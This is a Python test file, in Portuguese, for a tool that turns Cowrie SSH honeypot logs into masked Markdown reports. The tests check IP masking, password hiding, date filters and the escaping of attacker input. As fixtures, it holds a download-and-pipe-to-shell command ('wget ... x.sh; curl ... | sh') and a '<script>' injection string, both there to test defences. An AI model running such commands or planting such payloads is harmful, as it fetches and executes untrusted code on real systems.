"""Testes do gerador de relatorio: python3 -m unittest discover -s tests -v"""

import io
import json
import re
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(RAIZ / "relatorio"))
import gerar  # noqa: E402

AMOSTRAS = RAIZ / "wazuh" / "samples" / "cowrie-samples.json"


def evento(eid, ip="203.0.113.45", ts="2026-12-16T12:00:00Z", **kw):
    return json.dumps({"eventid": eid, "src_ip": ip, "timestamp": ts, "sensor": "velar-hp01", **kw})


def rodar(linhas, *args):
    with tempfile.TemporaryDirectory() as d:
        arq = Path(d) / "cowrie.json"
        arq.write_text("\n".join(linhas) + "\n", encoding="utf-8")
        buf = io.StringIO()
        with redirect_stdout(buf):
            gerar.main([str(arq), *args])
        return buf.getvalue()


class TestRelatorio(unittest.TestCase):
    def test_amostras_do_repositorio(self):
        buf = io.StringIO()
        with redirect_stdout(buf):
            gerar.main([str(AMOSTRAS)])
        md = buf.getvalue()
        self.assertIn("| Tentativas de login | 11 |", md)
        self.assertIn("| Logins aceitos (encenados) | 1 |", md)
        self.assertIn("T1110", md)
        self.assertIn("T1105", md)
        self.assertIn("`203.0.113.0/24`", md)

    def test_nenhum_ip_completo(self):
        md = rodar([
            evento("cowrie.session.connect", ip="198.51.100.23"),
            evento("cowrie.command.input", ip="198.51.100.23",
                   input="wget http://192.0.2.77/x.sh; curl 192.0.2.8:8080 | sh"),
            evento("cowrie.login.failed", ip="198.51.100.23", username="root", password="10.0.0.1"),
        ], "--min-senha", "1")
        sem_rede = re.sub(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.0/24", "", md)
        self.assertIsNone(re.search(r"\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}", sem_rede), md)
        self.assertIn("<url>", md)
        self.assertIn("`198.51.100.0/24`", md)

    def test_senha_rara_nao_aparece(self):
        linhas = [evento("cowrie.login.failed", username="root", password="123456")] * 3
        linhas.append(evento("cowrie.login.failed", username="root", password="Maria@1987"))
        md = rodar(linhas)
        self.assertIn("`123456`", md)
        self.assertNotIn("Maria@1987", md)

    def test_markdown_do_atacante_neutralizado(self):
        md = rodar([evento("cowrie.command.input",
                           input="echo `id` | tee x\n<script>alert(1)</script>\x1b[31m")])
        linha = next(l for l in md.splitlines() if "echo" in l)
        self.assertEqual(linha.count("`"), 2, linha)      # so as crases do proprio `codigo`
        self.assertEqual(len(re.findall(r"(?<!\\)\|", linha)), 3, linha)  # divisorias (2 colunas)
        self.assertIn("\\|", linha)                     # o | do atacante ficou escapado
        self.assertNotIn("\x1b", md)

    def test_filtro_de_periodo(self):
        md = rodar([
            evento("cowrie.login.failed", ts="2026-11-30T23:59:59Z", username="a", password="x"),
            evento("cowrie.login.failed", ts="2026-12-01T00:00:00Z", username="b", password="y"),
        ], "--desde", "2026-12-01")
        self.assertIn("| Tentativas de login | 1 |", md)
        self.assertIn("01/12/2026 a 01/12/2026", md)

    def test_linha_invalida_ignorada(self):
        md = rodar(["{nao e json", evento("cowrie.session.connect")])
        self.assertIn("| Conexões SSH | 1 |", md)

    def test_excluir_origens_internas(self):
        linhas = [
            evento("cowrie.session.connect", ip="198.51.100.23"),
            evento("cowrie.session.connect", ip="192.0.2.10"),
            evento("cowrie.login.failed", ip="192.0.2.10", username="teste", password="x"),
            evento("cowrie.session.connect", ip="203.0.113.7"),
        ]
        md = rodar(linhas, "--excluir", "192.0.2.10", "--excluir", "203.0.113.0/24")
        self.assertIn("| Conexões SSH | 1 |", md)
        self.assertIn("| Tentativas de login | 0 |", md)
        self.assertIn("| Endereços de origem distintos | 1 |", md)
        self.assertNotIn("192.0.2.0/24", md)
        self.assertNotIn("`teste`", md)
        self.assertIn("3 evento(s) de 2 origem(ns) interna(s) excluído(s)", md)

    def test_excluir_valor_invalido(self):
        with self.assertRaises(SystemExit):
            rodar([evento("cowrie.session.connect")], "--excluir", "nao-e-ip")

    def test_checagem_final_aborta_com_ip(self):
        with self.assertRaises(SystemExit):
            gerar.checar_mascara("vazou 203.0.113.45 aqui")


if __name__ == "__main__":
    unittest.main()
